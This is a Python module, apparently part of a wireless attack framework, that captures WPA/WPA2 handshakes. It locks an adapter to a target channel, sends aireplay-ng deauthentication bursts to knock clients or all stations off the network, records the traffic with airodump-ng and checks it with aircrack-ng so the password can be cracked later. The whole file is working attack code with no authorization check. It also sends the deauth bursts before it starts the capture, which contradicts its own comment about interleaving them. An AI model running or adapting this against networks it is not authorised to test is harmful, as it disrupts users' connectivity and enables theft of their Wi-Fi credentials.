"""WPA/WPA2 4-way handshake capture.

Locks the adapter to the target channel, starts a targeted airodump capture,
sends deauth bursts to force a client reconnect, then verifies the capture
contains a valid handshake.
"""
from __future__ import annotations

import time

from ..core.events import Event, EventKind
from ..core.models import AttackResult, AttackType, Target
from ..runner.parsers import handshake_in_output
from .base import Attack, AttackContext


class HandshakeModule(Attack):
    name = "handshake"
    required_tools = ("airodump-ng", "aireplay-ng", "aircrack-ng")

    def run(self, ctx: AttackContext, target: Target) -> AttackResult:
        if target.channel is None:
            return AttackResult(AttackType.HANDSHAKE, target.bssid, False,
                                detail="unknown channel")

        cap_prefix = ctx.capture_path(f"hs-{target.bssid.replace(':', '')}")
        ctx.events.emit(Event(EventKind.ATTACK_STARTED,
                              f"Handshake capture on {target.essid or target.bssid}"))

        if ctx.config.dry_run:
            return AttackResult(AttackType.HANDSHAKE, target.bssid, False,
                                detail="dry-run: would deauth + capture")

        ctx.hal.set_channel(ctx.adapter, target.channel)

        # Start the capture in the background for the capture window.
        capture_cmd = [
            "airodump-ng", "--bssid", target.bssid, "-c", str(target.channel),
            "-w", cap_prefix, "--output-format", "pcap", ctx.adapter.iface,
        ]

        # Fire deauth bursts while the capture runs. We interleave by sending a
        # burst, briefly waiting, and relying on the capture window to overlap.
        self._deauth(ctx, target)
        ctx.runner.spawn(capture_cmd, ctx.config.handshake_timeout,
                         on_line=lambda ln: ctx.events.emit(
                             Event(EventKind.ATTACK_PROGRESS, ln)))

        cap_file = f"{cap_prefix}-01.cap"
        verify = ctx.runner.run(["aircrack-ng", cap_file], timeout=30)
        if handshake_in_output(verify.stdout):
            target.has_handshake = True
            ctx.events.emit(Event(EventKind.ATTACK_FINISHED,
                                  f"Handshake captured: {target.bssid}"))
            return AttackResult(AttackType.HANDSHAKE, target.bssid, True,
                                artifact=cap_file, detail="valid 4-way handshake")

        ctx.events.emit(Event(EventKind.ATTACK_FINISHED,
                              f"No handshake: {target.bssid}"))
        return AttackResult(AttackType.HANDSHAKE, target.bssid, False,
                            detail="no handshake captured")

    def _deauth(self, ctx: AttackContext, target: Target) -> None:
        """Deauth associated clients if known, else broadcast."""
        targets = [c.mac for c in target.clients] or [None]
        for client in targets:
            cmd = ["aireplay-ng", "--deauth", str(ctx.config.deauth_bursts),
                   "-a", target.bssid]
            if client:
                cmd += ["-c", client]
            cmd.append(ctx.adapter.iface)
            ctx.runner.run(cmd, timeout=15)
            time.sleep(0.2)
